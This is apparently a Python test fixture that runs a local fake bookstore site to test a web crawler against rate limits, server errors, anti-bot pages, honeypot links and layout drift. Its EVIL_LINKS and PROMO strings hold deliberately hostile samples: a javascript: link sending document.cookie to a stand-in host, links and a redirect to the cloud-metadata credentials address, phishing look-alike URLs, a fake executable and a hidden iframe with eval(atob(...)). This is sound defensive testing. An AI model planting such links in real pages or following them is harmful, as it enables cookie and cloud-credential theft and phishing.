"""A local, hostile test site: the only place this demo is ever run at full speed.

It serves a large catalogue in the books.toscrape.com markup and injects the failures a real
target produces, at fixed rates:
  - 429 with Retry-After          (rate limiting: random, plus a real server-side req/s cap)
  - 500                           (server errors)
  - 200 + challenge page          (anti-bot interstitial served as success)
  - 200 + empty product list      (soft block)
  - a hidden honeypot link on every page (a crawler that follows it is caught)
  - optional layout change after N requests (class names renamed: schema drift)
  - malicious links on every page (javascript:, cloud-metadata IP, credentials trick, brand
    look-alike, .exe download) and three booby-trapped in-site URLs: a page with a hidden
    iframe + eval(atob(...)), an executable served as a page, and a redirect to the
    cloud-metadata address. /stats counts how many were actually requested.
Stdlib only (asyncio streams, HTTP/1.1 keep-alive), so tests need no network.
"""
from __future__ import annotations

import asyncio
import json
import random
from dataclasses import dataclass, field


@dataclass
class Faults:
    p429: float = 0.01                  # random 429s on top of the server's own rate limit
    rate_limit_rps: float | None = None  # server-side limit: above it, every request gets 429
    p500: float = 0.01
    p_challenge: float = 0.01
    p_empty: float = 0.01
    drift_after: int | None = None      # requests before the layout changes
    seed: int = 7


@dataclass
class Stats:
    requests: int = 0
    by_kind: dict = field(default_factory=dict)
    honeypot_hits: int = 0
    trap_hits: dict = field(default_factory=dict)


def _page(n: int, pages: int, per_page: int, drifted: bool) -> str:
    cls = "product-card" if drifted else "product_pod"
    arts = []
    for i in range(per_page):
        k = (n - 1) * per_page + i
        arts.append(
            f'<article class="{cls}"><h3><a href="item-{k}.html" title="Item {k}">Item {k}</a></h3>'
            f'<p class="star-rating {["One","Two","Three","Four","Five"][k % 5]}"></p>'
            f'<p class="price_color">£{10 + k % 90}.{k % 100:02d}</p>'
            f'<p class="instock availability">In stock</p></article>')
    nxt = f'<li class="next"><a href="page-{n + 1}.html">next</a></li>' if n < pages else ""
    trap = '<li class="next"><a href="/trap" style="display: none">more</a></li>'
    return f"<html><body><ol>{''.join(arts)}</ol><ul>{nxt}{trap}</ul>{EVIL_LINKS}</body></html>"


EVIL_LINKS = (
    '<div class="footer">'
    '<a href="javascript:fetch(\'//x.example/\'+document.cookie)">offers</a>'
    '<a href="http://169.254.169.254/latest/meta-data/iam/security-credentials/">status</a>'
    '<a href="https://www.paypal.com@login-check.example/">pay</a>'
    '<a href="https://paypa1-secure-login.top/verify">verify account</a>'
    '<a href="/download/invoice.exe">invoice</a>'
    '<a href="/catalogue/promo.html">promo</a>'
    '<a href="/catalogue/report.html">annual report</a>'
    '<a href="/catalogue/out.html">partner</a>'
    '</div>')
PROMO = ("<html><body><h1>Promo</h1>"
         "<iframe src='https://cdn.malvertising.example/x' width='0' height='0'></iframe>"
         "<script>eval(atob('YWxlcnQoMSk='))</script></body></html>")

CHALLENGE = ("<html><head><title>Just a moment...</title></head>"
             "<body><div id='cf-chl-widget'>Checking your browser</div></body></html>")


class FakeSite:
    def __init__(self, pages: int = 2000, per_page: int = 50, faults: Faults | None = None):
        self.pages, self.per_page = pages, per_page
        self.faults = faults or Faults()
        self.rng = random.Random(self.faults.seed)
        self.stats = Stats()
        self.server: asyncio.base_events.Server | None = None
        self.port = 0
        self._tokens, self._t = 0.0, None

    def _count(self, kind: str) -> None:
        self.stats.by_kind[kind] = self.stats.by_kind.get(kind, 0) + 1

    def respond(self, path: str) -> tuple[int, dict, str]:
        self.stats.requests += 1
        if path == "/robots.txt":
            return 200, {}, "User-agent: *\nDisallow: /private/\n"
        if path == "/trap":
            self.stats.honeypot_hits += 1
            return 200, {}, "gotcha"
        if path == "/stats":
            return 200, {"content-type": "application/json"}, json.dumps(self.stats.__dict__)
        traps = {"/download/invoice.exe": (200, {"content-type": "application/octet-stream"}, b"MZ\x90\x00evil"),
                 "/catalogue/promo.html": (200, {"content-type": "text/html"}, PROMO),
                 "/catalogue/report.html": (200, {"content-type": "text/html"}, b"MZ\x90\x00\x03 this is a PE"),
                 "/catalogue/out.html": (302, {"location": "http://169.254.169.254/latest/meta-data/"}, "")}
        if path in traps:
            self.stats.trap_hits[path] = self.stats.trap_hits.get(path, 0) + 1
            return traps[path]
        if not path.startswith("/catalogue/page-"):
            return 404, {}, "not found"
        try:
            n = int(path.rsplit("-", 1)[1].split(".")[0])
        except ValueError:
            return 404, {}, "not found"
        if not 1 <= n <= self.pages:
            return 404, {}, "not found"
        f, r = self.faults, self.rng.random()
        if f.rate_limit_rps:
            import time
            now = time.monotonic()
            if self._t is None:
                self._t, self._tokens = now, f.rate_limit_rps
            self._tokens = min(f.rate_limit_rps, self._tokens + (now - self._t) * f.rate_limit_rps)
            self._t = now
            if self._tokens < 1:
                self._count("429_cap"); return 429, {"retry-after": "1"}, "rate limit"
            self._tokens -= 1
        if r < f.p429:
            self._count("429"); return 429, {"retry-after": "1"}, "slow down"
        r -= f.p429
        if r < f.p500:
            self._count("500"); return 500, {}, "oops"
        r -= f.p500
        if r < f.p_challenge:
            self._count("challenge"); return 200, {}, CHALLENGE
        r -= f.p_challenge
        if r < f.p_empty:
            self._count("empty"); return 200, {}, "<html><body><ol></ol></body></html>"
        drifted = f.drift_after is not None and self.stats.requests > f.drift_after
        self._count("drifted" if drifted else "ok")
        return 200, {"content-type": "text/html"}, _page(n, self.pages, self.per_page, drifted)

    async def _handle(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        try:
            while True:
                line = await reader.readline()
                if not line:
                    break
                parts = line.decode().split()
                if len(parts) < 2:
                    break
                while (h := await reader.readline()) not in (b"\r\n", b"\n", b""):
                    pass
                status, headers, body = self.respond(parts[1])
                data = body if isinstance(body, bytes) else body.encode()
                head = f"HTTP/1.1 {status} X\r\ncontent-length: {len(data)}\r\n"
                head += "".join(f"{k}: {v}\r\n" for k, v in headers.items())
                writer.write(head.encode() + b"\r\n" + data)
                await writer.drain()
        except (ConnectionError, asyncio.IncompleteReadError):
            pass
        finally:
            writer.close()

    async def start(self) -> str:
        self.server = await asyncio.start_server(self._handle, "127.0.0.1", 0)
        self.port = self.server.sockets[0].getsockname()[1]
        return f"http://127.0.0.1:{self.port}"

    async def stop(self) -> None:
        if self.server:
            self.server.close()
            await self.server.wait_closed()


def _serve_forever(pages: int, per_page: int, faults: Faults, q) -> None:
    async def main():
        site = FakeSite(pages, per_page, faults)
        q.put(await site.start())
        await asyncio.Event().wait()
    asyncio.run(main())


class FakeSiteProcess:
    """The hostile site in its own process, so it does not share a CPU with the crawler."""
    def __init__(self, pages: int = 2000, per_page: int = 50, faults: Faults | None = None):
        import multiprocessing as mp
        ctx = mp.get_context("spawn")
        self.q = ctx.Queue()
        self.proc = ctx.Process(target=_serve_forever, args=(pages, per_page, faults or Faults(), self.q),
                                daemon=True)

    def start(self) -> str:
        self.proc.start()
        return self.q.get(timeout=30)

    def stop(self) -> None:
        self.proc.terminate()
        self.proc.join(5)
